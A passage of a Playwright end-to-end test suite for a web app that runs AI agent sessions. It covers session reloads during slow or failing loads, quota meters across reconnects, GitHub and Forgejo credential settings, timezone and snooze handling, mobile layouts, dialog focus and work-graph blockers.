  await expect(phase(page)).toHaveAttribute('data-phase', 'idle');
  expect(methods().slice(before)).toEqual(['session/load', 'session/close', 'session/load']);
  // And the session is live on the socket: a message runs a turn.
  const box = page.getByRole('textbox', { name: 'Prompt' });
  await box.fill('And once more, back again');
  await box.press('Enter');
  await expect(permissionCard(page)).toBeVisible();
});

test('a session left and entered again over and over while its load is slow catches up afterwards', async ({ page }) => {
  await page.setViewportSize({ width: 1400, height: 900 });
  // Every load the page sends for the session it keeps coming back to.
  const loads: string[] = [];
  page.on('websocket', (socket) =>
    socket.on('framesent', ({ payload }) => {
      const message = JSON.parse(String(payload));
      if (message.method === 'session/load') loads.push(message.params?.sessionId);
    }),
  );
  const first = 'Say something, left and returned to while loading';
  const other = 'Say something, alongside the slow one';
  const firstId = await createSession(page, first);
  await finishTurn(page);
  await createSession(page, other);
  await finishTurn(page);
  const nav = page.getByRole('navigation', { name: 'Sessions' });
  const row = (prompt: string) => nav.getByTestId('session-row').filter({ hasText: prompt });
  const loadsOf = () => loads.filter((id) => id === firstId).length;

  // In and out of the first session several times while its load is on its way: each stop is one the load's barrier has
  // to answer, and each entry after the first shows the chat the UI kept (#93).
  const before = loadsOf();
  await page.request.post('/_mock/slow-loads?for=3000');
  for (let round = 0; round < 3; round++) {
    await row(first).click();
    await row(other).click();
  }
  await page.request.post('/_mock/slow-loads?for=0');

  // Going back in loads it: nothing is left waiting on a barrier that never comes down. One load, not one per entry:
  // the entries that the load outlived are no longer the view's, and a load each would run beside each other over the
  // same fields.
  await row(first).click();
  await expect(agentMessages(page).filter({ hasText: FINAL })).toBeVisible({ timeout: 20_000 });
  await expect(phase(page)).toHaveAttribute('data-phase', 'idle');
  // Not one load per entry: the entries the load outlived are no longer the view's, and a load each would run beside
  // each other over the same transcript fields (#93).
  expect(loadsOf() - before).toBeLessThan(3);
  // And no replay was applied twice: the message reads once, not once per load.
  await expect(agentMessages(page).filter({ hasText: FINAL })).toHaveCount(1);
  const box = page.getByRole('textbox', { name: 'Prompt' });
  await box.fill('And once more, back again');
  await box.press('Enter');
  await expect(permissionCard(page)).toBeVisible();
});

test("a session whose load keeps failing doesn't disturb the list or the meters, or the socket", async ({ page }) => {
  await page.setViewportSize({ width: 1400, height: 900 });
  const sockets: PageSocket[] = [];
  page.on('websocket', (socket) => sockets.push(socket));
  await setWorkQuota(page, 20);
  try {
    const waiting = 'Propose a PR for sloppod, the list follows it';
    const waitingId = await createSession(page, waiting);
    await finishTurn(page);
    const other = 'Say something, its load will fail';
    await createSession(page, other);
    await finishTurn(page);
    const nav = page.getByRole('navigation', { name: 'Sessions' });
    const row = nav.getByTestId('session-row').filter({ hasText: waiting });
    await expect(row.getByTestId('phase')).toHaveText('Waiting on you');
    const meter = page.getByTestId('sidebar').getByTestId('quota-window');
    await expect(meter).toContainText('20%');

    // Each created session reloaded the page, so this is the socket it has now.
    const socketsBefore = sockets.length;
    // The runtime can't read a session for a while: opening it fails over and over, with backoff.
    await page.request.post('/_mock/fail-loads?for=4000');
    await nav.getByTestId('session-row').filter({ hasText: waiting }).click();
    await expect(page.getByText('the runtime could not read the session')).toBeVisible();

    // Meanwhile the list and the meters follow what the runtime pushes, on the same socket.
    await setWorkQuota(page, 70);
    await expect(meter).toContainText('70%');
    const proposals: { id: string; status: string }[] = await (await page.request.get(`/api/v1/proposals?session=${waitingId}`)).json();
    await page.request.post(`/api/v1/proposals/${proposals.find((p) => p.status === 'pending')!.id}/reject`, { data: {} });
    await expect(row.getByTestId('phase')).not.toHaveText('Waiting on you');

    // And the session loads on its own once the runtime can read it. Nothing reconnected on the way.
    await expect(page.getByText('the runtime could not read the session')).toBeHidden({ timeout: 20_000 });
    await expect(page.getByRole('textbox', { name: 'Prompt' })).toBeEnabled();
    expect(sockets).toHaveLength(socketsBefore);
    expect(sockets[socketsBefore - 1].isClosed()).toBe(false);
  } finally {
    await setWorkQuota(page, null);
  }
});

test("a consumer that failed early tries again though a later one is still loading", async ({ page }) => {
  await page.setViewportSize({ width: 1400, height: 900 });
  const sockets: PageSocket[] = [];
  page.on('websocket', (socket) => sockets.push(socket));
  await setWorkQuota(page, 20);
  try {
    await createSession(page, 'Say something, the meters fail first');
    await finishTurn(page);
    const meter = page.getByTestId('sidebar').getByTestId('quota-window');
    await expect(meter).toContainText('20%');

    // After the reconnect the quotas fail once; the session's load, which comes after, takes longer than the retry's
    // first delay, so the connection is still coming up when it's due.
    let calls = 0;
    await page.route('**/api/v1/quotas', (route) =>
      ++calls === 1 ? route.fulfill({ status: 500, json: { error: { code: 'internal', message: 'the quotas are unavailable' } } }) : route.fallback(),
    );
    const socketsBefore = sockets.length;
    await page.request.post('/_mock/drop?slowload=3000');
    await expect.poll(() => calls).toBe(1);
    // The retry comes once the session's load is through and the connection is up, not before and not never.
    await expect.poll(() => calls, { timeout: 20_000 }).toBe(2);
    await setWorkQuota(page, 70);
    await expect(meter).toContainText('70%');
    // One reconnect, and nothing else.
    expect(sockets).toHaveLength(socketsBefore + 1);
  } finally {
    await setWorkQuota(page, null);
  }
});

test("a fetch left pending across a reconnect doesn't cancel the retry of the new connection's", async ({ page }) => {
  await page.setViewportSize({ width: 1400, height: 900 });
  await setWorkQuota(page, 20);
  try {
    // The page's first quotas fetch is held; the one after the reconnect fails; the held one is let go afterwards.
    let calls = 0;
    let release!: () => void;
    const released = new Promise<void>((resolve) => (release = resolve));
    await page.route('**/api/v1/quotas', async (route) => {
      const call = ++calls;
      if (call === 1) {
        const response = await route.fetch();
        await released;
        await route.fulfill({ response });
      } else if (call === 2) {
        await route.fulfill({ status: 500, json: { error: { code: 'internal', message: 'the quotas are unavailable' } } });
      } else {
        await route.fallback();
      }
    });
    await page.goto('/settings');
    await expect.poll(() => calls).toBe(1);
    await page.request.post('/_mock/drop');
    await expect.poll(() => calls).toBe(2);
    release();
    // The held fetch is old news; the retry of the failed one still comes, and fills the meters.
    await expect(page.getByTestId('sidebar').getByTestId('quota-window')).toContainText('20%', { timeout: 20_000 });
    expect(calls).toBeGreaterThanOrEqual(3);
  } finally {
    await setWorkQuota(page, null);
  }
});

test("a connection's quotas fetched after a newer connection's never replace them", async ({ page }) => {
  // The first connection's fetch is held back until the connection has dropped and come back with its own.
  let first: (() => void) | undefined;
  const firstLanded = new Promise<void>((resolve) => (first = resolve));
  let read: (() => void) | undefined;
  const firstRead = new Promise<void>((resolve) => (read = resolve));
  let held = false;
  await page.route('**/api/v1/quotas', async (route) => {
    if (held) return route.continue();
    held = true;
    const response = await route.fetch();
    read?.();
    await new Promise((resolve) => setTimeout(resolve, 3000));
    await route.fulfill({ response });
    first?.();
  });
  await setWorkQuota(page, 20);
  try {
    await page.goto('/settings');
    const meter = page.getByTestId('sidebar').getByTestId('quota-window');
    // The held fetch has read 20%; then it's 30%, pushed.
    await firstRead;
    await setWorkQuota(page, 30);
    await expect(meter).toContainText('30%');
    const refetched = page.waitForResponse('**/api/v1/quotas');
    await page.request.post('/_mock/drop');
    await refetched;
    await expect(meter).toContainText('30%');
    // The first fetch, with 20%, lands now; it's older than what's shown, and changes nothing.
    await firstLanded;
    await page.waitForTimeout(300);
    await expect(meter).toContainText('30%', { timeout: 1000 });
  } finally {
    await setWorkQuota(page, null);
  }
});

test('only the transcript scrolls, not the page around it', async ({ page }) => {
  await page.setViewportSize({ width: 1000, height: 500 });
  await createSession(page, 'Give me a long answer in sloppod');
  await expect(page.getByText('The end.')).toBeInViewport({ timeout: 20_000 });
  const transcript = page.getByTestId('transcript-scroller');
  // Anything in the transcript laid out outside its scroller would stretch what's around it, most with the transcript
  // scrolled to the top.
  await transcript.evaluate((element) => element.scrollTo({ top: 0 }));
  const overflowing = await transcript.evaluate((element) => {
    const found = [];
    for (let ancestor = element.parentElement; ancestor; ancestor = ancestor.parentElement) {
      if (ancestor.scrollHeight > ancestor.clientHeight) found.push(ancestor.className);
    }
    return { transcript: element.scrollHeight > element.clientHeight, found };
  });
  expect(overflowing).toEqual({ transcript: true, found: [] });
  await expect(page.getByRole('textbox', { name: 'Prompt' })).toBeInViewport({ ratio: 1 });
});

test('a GitHub account is checked when added, and shows whose it is, what it reaches and when it expires', async ({ page }) => {
  await page.goto('/settings');
  const section = page.getByTestId('credentials-github-user');
  const row = (name: string) => section.getByTestId('credential').filter({ hasText: name });
  const add = async (name: string, token: string) => {
    await section.getByRole('button', { name: 'Add GitHub account' }).click();
    await section.getByLabel('Name', { exact: true }).fill(name);
    await section.getByLabel('Fine-grained personal access token', { exact: true }).fill(token);
    await section.getByRole('button', { name: 'Save' }).click();
  };
  await expect(section).toContainText('No GitHub account yet');

  await add('Classic', 'ghp_classic');
  await expect(section.getByText("that's a classic token")).toBeVisible();
  await section.getByRole('button', { name: 'Cancel' }).click();

  await add('Mine', 'github_pat_mine');
  await expect(row('Mine')).toContainText('Account: bo0tzz');
  await expect(row('Mine').getByTestId('token-repositories')).toHaveText('Reaches 2 repositories');
  await expect(row('Mine').getByTestId('token-repositories')).toHaveAttribute('title', 'bo0tzz/sloppod\nbo0tzz/dotfiles');
  await expect(row('Mine').getByTestId('token-expiry')).toHaveAttribute('data-level', 'ok');
  await expect(page.getByText('github_pat_mine')).toHaveCount(0);

  await add('Expiring', 'github_pat_soon');
  const expiry = row('Expiring').getByTestId('token-expiry');
  await expect(expiry).toHaveAttribute('data-level', 'soon');
  await expect(expiry).toContainText('Expires in 3 days; make a new token and replace this one');

  for (const name of ['Mine', 'Expiring']) {
    await row(name).getByRole('button', { name: `Delete ${name}` }).click();
    await page.getByRole('button', { name: 'Delete', exact: true }).click();
    await expect(row(name)).toHaveCount(0);
  }
});

test("a GitHub account's repositories can be read again from Settings, keeping the account", async ({ page }) => {
  await page.request.post('/api/v1/credentials', {
    data: { kind: 'github-user', name: 'Widened', secret: 'github_pat_widened_settings', config: {} },
  });
  try {
    await page.goto('/settings');
    const row = page.getByTestId('credentials-github-user').getByTestId('credential').filter({ hasText: 'Widened' });
    const reach = row.getByTestId('token-repositories');
    await expect(reach).toHaveText('Reaches 2 repositories');
    await row.getByRole('button', { name: 'Refresh repositories' }).click();
    await expect(reach).toHaveText('Reaches 3 repositories');
    await expect(reach).toHaveAttribute('title', 'bo0tzz/sloppod\nbo0tzz/dotfiles\nbo0tzz/fresh');
    await expect(row).toHaveCount(1);
  } finally {
    await deleteGitHubTokens(page);
  }
});

test('a Forgejo account is added as a bot or as the user, and one limited to repositories says what it needs (ADR 40)', async ({ page }) => {
  await page.goto('/settings');
  const section = page.getByTestId('credentials-forgejo');
  const row = (name: string) => section.getByTestId('credential').filter({ hasText: name });
  const save = section.getByRole('button', { name: 'Save' });
  await expect(section).toContainText('No Forgejo account yet');

  await section.getByRole('button', { name: 'Add Forgejo account' }).click();
  await section.getByLabel('Name', { exact: true }).fill('Robots');
  const link = section.getByTestId('secret-link').getByRole('link');
  await section.getByLabel('Address', { exact: true }).fill('git.exam');
  await expect(link).toHaveCount(0);
  await section.getByLabel('Address', { exact: true }).fill('https://git.example.com');
  await expect(link).toHaveAttribute('href', 'https://git.example.com/user/settings/applications');
  await section.getByLabel('Access token', { exact: true }).fill('forgejo-limited');
  // Whose account it is has no default: nothing is saved until the user says.
  await expect(save).toBeDisabled();
  await section.getByRole('radio', { name: /^A bot's/ }).check();
  await save.click();
  await expect(section.getByText("doesn't let this token say whose it is (403)")).toBeVisible();

  const details = section.getByTestId('credential-details');
  await details.getByLabel('Username').fill('robot');
  await details.getByLabel('Repositories').fill('forge/tools\ngit.example.com/forge/docs');
  const adding = page.waitForRequest((request) => request.method() === 'POST' && request.url().endsWith('/credentials'));
  await save.click();
  expect((await adding).postDataJSON()).toEqual({
    kind: 'forgejo',
    name: 'Robots',
    secret: 'forgejo-limited',
    config: { url: 'https://git.example.com', account: 'bot', login: 'robot', repositories: ['forge/tools', 'git.example.com/forge/docs'] },
  });
  await expect(row('Robots').getByTestId('token-account')).toHaveText("A bot's account: robot on git.example.com");
  await expect(row('Robots').getByTestId('token-repositories')).toHaveText('Reaches 2 repositories, can push to 1');
  await expect(row('Robots').getByTestId('token-repositories')).toHaveAttribute(
    'title',
    'git.example.com/forge/tools\ngit.example.com/forge/docs (read-only)',
  );
  await expect(row('Robots').getByTestId('token-checked')).toHaveText('Checked just now');

  // Made again for other repositories, its new token takes them with it.
  await row('Robots').getByRole('button', { name: 'Replace access token' }).click();
  const renewing = row('Robots').getByTestId('replace-secret-form');
  await expect(renewing.getByLabel('Repositories')).toHaveValue('git.example.com/forge/tools\ngit.example.com/forge/docs');
  await renewing.getByLabel('New access token').fill('forgejo-limited-again');
  await renewing.getByLabel('Repositories').fill('forge/other');
  await renewing.getByRole('button', { name: 'Save' }).click();
  await expect(row('Robots').getByTestId('token-repositories')).toHaveText('Reaches 1 repository, can push to 1');

  // Read again, a token limited to named repositories is read for those the user names now.
  await row('Robots').getByRole('button', { name: 'Refresh repositories' }).click();
  const rereading = row('Robots').getByTestId('refresh-form');
  await expect(rereading.getByLabel('Repositories')).toHaveValue('git.example.com/forge/other');
  await rereading.getByLabel('Repositories').fill('forge/other\nforge/docs');
  const refreshed = page.waitForRequest((request) => request.method() === 'POST' && request.url().endsWith('/refresh'));
  await rereading.getByRole('button', { name: 'Refresh', exact: true }).click();
  expect((await refreshed).postDataJSON()).toEqual({ repositories: ['forge/other', 'forge/docs'] });
  await expect(row('Robots').getByTestId('token-repositories')).toHaveText('Reaches 2 repositories, can push to 1');
  await expect(rereading).toHaveCount(0);

  // Its webhook's secret is set from its row, for the Forgejo's own path, and never shown.
  const webhook = row('Robots').getByTestId('webhook-status');
  await expect(webhook).toHaveText('No webhook: git.example.com is polled');
  await row('Robots').getByRole('button', { name: 'Set webhook secret' }).click();
  await expect(row('Robots').getByTestId('webhook-form')).toContainText('/webhooks/forgejo');
  await row('Robots').getByLabel('Webhook secret').fill('forgejo-hook-secret');
  await row('Robots').getByTestId('webhook-form').getByRole('button', { name: 'Save' }).click();
  await expect(webhook).toHaveText('Webhook secret set');
  await expect(page.getByText('forgejo-hook-secret')).toHaveCount(0);

  // Any other token says both itself, and only what was filled in is sent.
  await section.getByRole('button', { name: 'Add Forgejo account' }).click();
  await section.getByLabel('Name', { exact: true }).fill('Me');
  await section.getByLabel('Address', { exact: true }).fill('https://git.example.com');
  await section.getByRole('radio', { name: /^My own/ }).check();
  await section.getByLabel('Access token', { exact: true }).fill('forgejo-widened');
  const second = page.waitForRequest((request) => request.method() === 'POST' && request.url().endsWith('/credentials'));
  await save.click();
  expect((await second).postDataJSON().config).toEqual({ url: 'https://git.example.com', account: 'personal' });
  await expect(row('Me').getByTestId('token-account')).toHaveText('Your own account: bo0tzz on git.example.com');
  await row('Me').getByRole('button', { name: 'Refresh repositories' }).click();
  await expect(row('Me').getByTestId('token-repositories')).toHaveText('Reaches 3 repositories, can push to 2');

  // A new token takes its place, unless the Forgejo refuses it.
  await row('Me').getByRole('button', { name: 'Replace access token' }).click();
  const replacing = row('Me').getByTestId('replace-secret-form');
  await replacing.getByLabel('New access token').fill('forgejo-refused');
  await replacing.getByRole('button', { name: 'Save' }).click();
  await expect(replacing.getByText('git.example.com refused the token')).toBeVisible();
  await replacing.getByLabel('New access token').fill('forgejo-new');
  await replacing.getByRole('button', { name: 'Save' }).click();
  await expect(row('Me').getByTestId('token-repositories')).toHaveText('Reaches 2 repositories, can push to 1');

  for (const name of ['Robots', 'Me']) {
    await row(name).getByRole('button', { name: `Delete ${name}` }).click();
    await page.getByRole('button', { name: 'Delete', exact: true }).click();
    await expect(row(name)).toHaveCount(0);
  }
});

test('a session at its usage limit says when it carries on', async ({ page }) => {
  await page.setViewportSize({ width: 1400, height: 900 });
  await createSession(page, 'Hit the limit');
  await finishTurn(page);
  await page.request.post('/_mock/limit?minutes=90');
  const banner = page.getByTestId('limited');
  await expect(banner).toContainText('usage limit');
  await expect(banner).toContainText('in 1 h 30 min');
  await expect(page.getByTestId('session-row').first().getByTestId('session-limited')).toBeVisible();

  await page.request.post('/_mock/limit?minutes=0');
  await expect(banner).toBeHidden();
  await expect(page.getByTestId('session-limited')).toBeHidden();
});

test("why the repository's tools weren't installed stays shown after the agent is up, until a start reports no problem", async ({ page }) => {
  // The mock's pod reports the problem as it's prepared, before the agent is up.
  const id = await createSession(page, 'Missing tools');
  await finishTurn(page);
  const banner = page.getByTestId('tools-problem');
  await expect(banner).toContainText("Some of the repository's tools weren't installed");
  const detail = banner.getByTestId('tools-problem-detail');
  await expect(detail).toBeHidden();
  await banner.getByText('Why?').click();
  await expect(detail).toContainText('node@22: not locked');

  await page.request.post(`/_mock/tools-problem?session=${id}`);
  await expect(banner).toBeHidden();
});

/**
 * Picks a timezone in Settings, without saving it. The list holds every zone a browser knows, so it scrolls, and until
 * the user scrolls it the list keeps realigning to the selected zone as its scroll buttons come and go — which moves
 * the option under the pointer and makes a click land on another one (#492). Scrolling it first, as a user would,
 * settles it.
 */
async function pickTimezone(page: Page, zone: string) {
  const setting = page.getByTestId('timezone-setting').getByRole('combobox', { name: 'Timezone' });
  await setting.click();
  await page.getByRole('listbox').hover();
  await page.mouse.wheel(0, -20_000);
  await page.getByRole('option', { name: zone, exact: true }).click();
  return setting;
}

/** Picks a timezone and saves it, as Settings asks: its sections save with a button (#370). */
async function setTimezone(page: Page, zone: string) {
  const setting = await pickTimezone(page, zone);
  await page.getByTestId('timezone-setting').getByRole('button', { name: 'Save' }).click();
  return setting;
}

test.describe('in Amsterdam', () => {
  test.use({ timezoneId: 'Europe/Amsterdam' });

  test('a user without a timezone gets the browser’s, and can choose another', async ({ page }) => {
    await page.request.post('/_mock/forget-timezone');
    await page.goto('/settings');
    const setting = page.getByTestId('timezone-setting').getByRole('combobox', { name: 'Timezone' });
    await expect(setting).toContainText('Europe/Amsterdam');
    await expect.poll(async () => (await (await page.request.get('/api/v1/settings')).json()).timezone).toBe('Europe/Amsterdam');

    // Picking one isn't saving it: this section saves with a button, like the others here (#370).
    await pickTimezone(page, 'Asia/Tokyo');
    await expect(setting).toContainText('Asia/Tokyo');
    await expect.poll(async () => (await (await page.request.get('/api/v1/settings')).json()).timezone).toBe('Europe/Amsterdam');

    await page.getByTestId('timezone-setting').getByRole('button', { name: 'Save' }).click();
    await expect.poll(async () => (await (await page.request.get('/api/v1/settings')).json()).timezone).toBe('Asia/Tokyo');

    // Once set, it's kept, whatever the browser's.
    await page.reload();
    await expect(setting).toContainText('Asia/Tokyo');
  });
});

test.describe('in UTC', () => {
  test.use({ timezoneId: 'UTC' });

  test('a browser in UTC gets UTC, which can be chosen again after another', async ({ page }) => {
    await page.request.post('/_mock/forget-timezone');
    await page.goto('/settings');
    const setting = page.getByTestId('timezone-setting').getByRole('combobox', { name: 'Timezone' });
    await expect.poll(async () => (await (await page.request.get('/api/v1/settings')).json()).timezone).toBe('UTC');
    await expect(setting).toContainText('UTC');

    await setTimezone(page, 'Asia/Tokyo');
    await expect(setting).toContainText('Asia/Tokyo');
    await setTimezone(page, 'UTC');
    await expect.poll(async () => (await (await page.request.get('/api/v1/settings')).json()).timezone).toBe('UTC');
  });

  test('a zone picked while a save is in flight is kept, to save next', async ({ page }) => {
    await page.request.post('/_mock/forget-timezone');
    await page.goto('/settings');
    const setting = page.getByTestId('timezone-setting').getByRole('combobox', { name: 'Timezone' });
    await expect.poll(async () => (await (await page.request.get('/api/v1/settings')).json()).timezone).toBe('UTC');

    // The save is slow, so the pick after it lands while it's in flight (#370).
    await page.request.post('/_mock/slow-settings?ms=700');
    await pickTimezone(page, 'Asia/Tokyo');
    await page.getByTestId('timezone-setting').getByRole('button', { name: 'Save' }).click();
    await pickTimezone(page, 'UTC');

    // The save landed with Asia/Tokyo, and the later pick is still there, to save next.
    await expect.poll(async () => (await (await page.request.get('/api/v1/settings')).json()).timezone).toBe('Asia/Tokyo');
    await expect(setting).toContainText('UTC');
    await expect(page.getByTestId('timezone-setting').getByRole('button', { name: 'Save' })).toBeEnabled();
  });

  test('the snooze choices follow a timezone chosen in Settings, without a reload', async ({ page }) => {
    await page.setViewportSize({ width: 1920, height: 1000 });
    await page.request.post('/_mock/forget-timezone');
    const id = await createSession(page, 'Highlight: Put the deploy check off until the morning');
    const panel = page.getByTestId('side-panel');
    // The menu has been open once already, in the browser's own zone.
    await panel.getByTestId('highlight-item').getByRole('button', { name: 'Snooze' }).click();
    await expect(page.getByRole('menuitem', { name: 'In an hour' })).toBeVisible();
    await page.keyboard.press('Escape');

    // Another timezone in Settings, and back to the session without a reload.
    await page.getByRole('link', { name: 'Settings', exact: true }).first().click();
    const setting = page.getByTestId('timezone-setting').getByRole('combobox', { name: 'Timezone' });
    await setTimezone(page, 'Asia/Tokyo');
    await expect.poll(async () => (await (await page.request.get('/api/v1/settings')).json()).timezone).toBe('Asia/Tokyo');
    await page.getByRole('navigation', { name: 'Sessions' }).getByRole('link', { name: /Put the deploy check off/ }).click();

    // Tomorrow morning is 09:00 in that zone, not in the one the menu was opened in before the change.
    await panel.getByTestId('highlight-item').getByRole('button', { name: 'Snooze' }).click();
    await page.getByRole('menuitem', { name: 'Tomorrow morning (09:00)' }).click();
    await expect.poll(async () => {
      const [highlight] = await (await page.request.get(`/api/v1/sessions/${id}/highlights`)).json();
      return highlight.snoozed_until ?? null;
    }).not.toBeNull();
    const [highlight] = await (await page.request.get(`/api/v1/sessions/${id}/highlights`)).json();
    const clockIn = (zone: string) =>
      new Intl.DateTimeFormat('en-GB', { timeZone: zone, hour: '2-digit', minute: '2-digit', hour12: false }).format(
        new Date(highlight.snoozed_until),
      );
    expect(clockIn('Asia/Tokyo')).toBe('09:00');
    expect(clockIn('UTC')).not.toBe('09:00');

    // The card says the same 09:00 the choice meant, in that zone: read in the browser's it would say 00:00.
    const until = page.getByTestId('highlight-card').filter({ hasText: 'Put the deploy check off' }).getByTestId('highlight-snoozed-until');
    await expect(until).toContainText('09:00');
    await expect(until).toHaveAttribute('title', /09:00/);
  });
});

test.describe('on a phone', () => {
  test.use({ viewport: { width: 390, height: 844 } });

  test('a question waits folded to one line, and unfolded keeps its actions in view', async ({ page }) => {
    await createSession(page, 'Please ask me how to do it');
    const panel = page.getByTestId('waiting-panel');
    const summary = page.getByTestId('waiting-summary');
    // This one comes in as a tool's question — a blocking one, which is what the mock's "ask me" asks (#481) — so the
    // summary names it that way; what this test is about is the folded layout.
    await expect(summary).toContainText('A tool asks: Please answer the following questions.');
    await expect(questionCard(page)).toBeHidden();
    expect((await panel.boundingBox())!.height).toBeLessThan(80);
    // Folded, it still takes focus the way the card would (#365), so a stray Esc keeps the questions.
    await expect(summary).toBeFocused();
    await page.keyboard.press('Escape');
    await expect(phase(page)).toHaveAttribute('data-phase', 'waiting');

    await summary.getByRole('button', { name: 'Answer' }).click();
    await expect(questionCard(page)).toBeFocused();
    expect((await panel.boundingBox())!.height).toBeLessThanOrEqual(844 * 0.4 + 1);
    await expect(questionCard(page).getByTestId('question-actions')).toBeInViewport();
    // No preview takes room until there's one to show: here, once an option is picked.
    await expect(questionCard(page).getByTestId('option-preview')).toHaveCount(0);
    await questionField(page, 'question_0').getByRole('radio', { name: /Exponential/ }).check();
    await expect(questionCard(page).getByTestId('option-preview')).toContainText('Math.min(500 * 2 ** attempt');
    await expect(questionCard(page).getByTestId('question-actions')).toBeInViewport();

    // It folds away again, keeping what was picked.
    await panel.getByRole('button', { name: 'Fold' }).click();
    await expect(summary).toBeVisible();
    await summary.getByRole('button', { name: 'Answer' }).click();
    await expect(questionField(page, 'question_0').getByRole('radio', { name: /Exponential/ })).toBeChecked();
  });

  test('folding keeps a half-answered question, even when nothing can be stored', async ({ page }) => {
    await page.addInitScript(() => {
      Storage.prototype.setItem = () => {
        throw new DOMException('Full', 'QuotaExceededError');
      };
    });
    await createSession(page, 'Please ask me how to do it');
    await page.getByTestId('waiting-summary').getByRole('button', { name: 'Answer' }).click();
    await questionField(page, 'question_0').getByRole('radio', { name: /Exponential/ }).check();
    await questionCard(page).getByRole('button', { name: 'Next' }).click();
    await expect(questionCard(page).getByTestId('question-step')).toHaveText('Question 2 of 2');

    await page.getByTestId('waiting-panel').getByRole('button', { name: 'Fold' }).click();
    await page.getByTestId('waiting-summary').getByRole('button', { name: 'Answer' }).click();
    await expect(questionCard(page)).toBeFocused();
    await expect(questionCard(page).getByTestId('question-step')).toHaveText('Question 2 of 2');
    await questionCard(page).getByRole('button', { name: 'Back' }).click();
    await expect(questionField(page, 'question_0').getByRole('radio', { name: /Exponential/ })).toBeChecked();
  });

  test("a permission request's diff wraps", async ({ page }) => {
    await createSession(page, 'Add backoff to the reconnect logic in sloppod');
    await page.getByTestId('waiting-summary').getByRole('button', { name: 'Review' }).click();
    const diff = permissionCard(page).getByTestId('diff').first();
    await expect(diff).toBeVisible();
    // Its lines wrap rather than scroll sideways.
    const lines = diff.locator('table').locator('..');
    expect(await lines.evaluate((element) => element.scrollWidth - element.clientWidth)).toBeLessThanOrEqual(0);
  });

  test("the model selector, and Revoke with its grant's menu, fit", async ({ page }) => {
    await createSession(page, 'Add backoff to the reconnect logic in sloppod');
    const model = page.getByTestId('model-select').getByRole('combobox');
    await expect(model).toContainText('Default · Sonnet');
    expect(await model.evaluate((element) => element.scrollWidth <= element.clientWidth)).toBe(true);

    await (await sessionDetails(page)).getByRole('button', { name: 'Manage grants' }).click();
    const revoke = page.getByTestId('grants').getByRole('button', { name: 'Revoke' }).first();
    const menu = page.getByTestId('grants').getByRole('button', { name: 'Change model' });
    const [revokeBox, selectBox] = [await revoke.boundingBox(), await menu.boundingBox()];
    expect(Math.abs(revokeBox!.y + revokeBox!.height / 2 - (selectBox!.y + selectBox!.height / 2))).toBeLessThan(8);
  });
});

test('dialogs take focus when they open and give it back when they close', async ({ page }) => {
  await createSession(page, 'Add backoff to the reconnect logic in sloppod');
  await finishTurn(page);
  const details = await sessionDetails(page);
  const focusInDialog = () => page.evaluate(() => Boolean(document.activeElement?.closest('[role="dialog"]')));

  // From the sidebar, every time: the first Esc closes the dialog, and focus goes back to the button that opened it.
  const manage = details.getByRole('button', { name: 'Manage grants' });
  for (let round = 0; round < 3; round++) {
    await manage.click();
    await expect(page.getByTestId('grants')).toBeVisible();
    await expect.poll(focusInDialog).toBe(true);
    await page.keyboard.press('Escape');
    await expect(page.getByTestId('grants')).toBeHidden();
    await expect(manage).toBeFocused();
  }

  const addRepo = details.getByRole('button', { name: 'Add repository…' });
  await addRepo.click();
  await expect(page.getByTestId('add-repo')).toBeVisible();
  await expect.poll(focusInDialog).toBe(true);
  await page.keyboard.press('Escape');
  await expect(page.getByRole('dialog')).toBeHidden();
  await expect(addRepo).toBeFocused();

  // From the session menu, opened with the keyboard: it focuses its first item, and focus goes back to ⋮.
  const menu = page.getByRole('button', { name: 'Session actions' });
  await menu.focus();
  await page.keyboard.press('Enter');
  await expect(page.getByRole('menuitem', { name: 'Settings' })).toBeFocused();
  await page.keyboard.press('ArrowDown');
  await expect(page.getByRole('menuitem', { name: 'Rename…' })).toBeFocused();
  await page.keyboard.press('Enter');
  await expect(page.getByRole('dialog')).toBeVisible();
  await expect.poll(focusInDialog).toBe(true);
  await page.keyboard.press('Escape');
  await expect(page.getByRole('dialog')).toBeHidden();
  await expect(menu).toBeFocused();

  // Not just from the menu: the proposals list gives focus back to its button.
  const proposals = page.getByRole('button', { name: 'Proposals' });
  await proposals.click();
  await expect(page.getByRole('dialog')).toBeVisible();
  await expect.poll(focusInDialog).toBe(true);
  await page.keyboard.press('Escape');
  await expect(page.getByRole('dialog')).toBeHidden();
  await expect(proposals).toBeFocused();
});

/** A new work graph with these items, made through the UI; returns the graph's page. Names are unique per test run. */
async function workGraph(page: Page, items: string[]): Promise<string> {
  const name = `plan-${Math.random().toString(36).slice(2, 8)}`;
  await page.goto('/work');
  await page.getByRole('textbox', { name: 'New graph' }).fill(name);
  await page.getByRole('button', { name: 'Create' }).click();
  await page.getByTestId('work-graphs').getByRole('link', { name }).click();
  await expect(page.getByTestId('session-title')).toHaveText(name);
  for (const title of items) {
    await page.getByRole('textbox', { name: 'New item' }).fill(title);
    await page.getByRole('button', { name: 'Add', exact: true }).click();
    await expect(page.getByTestId('work-tree').getByRole('button', { name: title, exact: true })).toBeVisible();
  }
  return name;
}

const workItemIn = (page: Page, section: string, title: string) =>
  page.getByTestId(section).locator(`[data-testid="work-item"][data-title="${title}"]`);

async function openWorkItem(page: Page, title: string) {
  await page.getByTestId('work-tree').getByRole('button', { name: title, exact: true }).click();
  const detail = page.getByTestId('work-item-detail');
  await expect(detail).toBeVisible();
  return detail;
}

test('a work graph shows what is up next first, then all items as a tree, without the finished ones until asked', async ({ page }) => {
  await workGraph(page, ['Design', 'Build', 'Ship']);
  const ready = page.getByTestId('work-ready');
  await expect(ready.getByTestId('work-item')).toHaveText([/Design/, /Build/, /Ship/]);

  // Build waits on Design: it leaves the ready list and says why.
  const build = await openWorkItem(page, 'Build');
  await build.getByRole('button', { name: 'Add a blocker' }).click();
  await build.getByRole('combobox', { name: 'Blocker' }).click();
  await page.getByRole('option', { name: 'Design' }).click();
  await build.getByRole('button', { name: 'Block' }).click();
  await expect(build.getByTestId('work-blockers')).toContainText('Design');
  await page.keyboard.press('Escape');
  await expect(ready.getByTestId('work-item')).toHaveText([/Design/, /Ship/]);
  await expect(workItemIn(page, 'work-tree', 'Build').getByTestId('blocked-by')).toHaveText('Blocked by Design');

  // A cycle is refused, with the reason.
  const design = await openWorkItem(page, 'Design');
  await design.getByRole('button', { name: 'Add a blocker' }).click();
  await design.getByRole('combobox', { name: 'Blocker' }).click();
  await page.getByRole('option', { name: 'Build' }).click();
  await design.getByRole('button', { name: 'Block' }).click();
  await expect(design).toContainText('would close a cycle');

  // Design done releases Build.
  await design.getByRole('combobox', { name: 'State' }).click();
